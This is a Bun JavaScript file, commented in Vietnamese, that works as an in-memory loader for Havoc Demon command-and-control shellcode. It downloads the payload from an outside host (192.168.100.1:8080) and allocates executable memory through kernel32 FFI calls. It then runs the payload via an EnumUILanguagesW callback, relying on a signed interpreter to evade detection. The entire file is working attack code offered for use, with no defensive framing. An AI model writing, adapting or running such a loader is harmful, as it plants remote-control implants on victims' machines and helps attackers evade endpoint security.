// bun_loader.js — BYOSI: Bun (bun:ffi) nạp Havoc Demon shellcode vào bộ nhớ
// Chạy: bun.exe run bun_loader.js   (Bun chính thức, Authenticode: Codeblog CORP)
import { dlopen, FFIType, ptr } from "bun:ffi";

const SHELLCODE_URL = "http://192.168.100.1:8080/demon.x64.bin";
const MEM_COMMIT = 0x1000;
const MEM_RESERVE = 0x2000;
const PAGE_EXECUTE_READWRITE = 0x40;

const res = await fetch(SHELLCODE_URL);
if (!res.ok) {
  console.error("fetch shellcode failed", res.status);
  process.exit(1);
}
const shellcode = new Uint8Array(await res.arrayBuffer());

const kernel32 = dlopen("kernel32.dll", {
  GetCurrentProcess: { args: [], returns: FFIType.ptr },
  VirtualAllocExNuma: {
    args: [FFIType.ptr, FFIType.ptr, FFIType.u32, FFIType.u32, FFIType.u32, FFIType.u32],
    returns: FFIType.ptr,
  },
  EnumUILanguagesW: { args: [FFIType.ptr, FFIType.u32, FFIType.u32], returns: FFIType.bool },
});

const msvcrt = dlopen("msvcrt.dll", {
  memcpy: { args: [FFIType.ptr, FFIType.ptr, FFIType.u32], returns: FFIType.ptr },
});

const hProc = kernel32.symbols.GetCurrentProcess();
const exec = kernel32.symbols.VirtualAllocExNuma(
  hProc, 0, shellcode.byteLength, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE, 0
);
if (!exec) {
  console.error("VirtualAllocExNuma failed");
  process.exit(1);
}
msvcrt.symbols.memcpy(exec, ptr(shellcode), shellcode.byteLength);
kernel32.symbols.EnumUILanguagesW(exec, 0, 0);
setInterval(() => {}, 1 << 30);
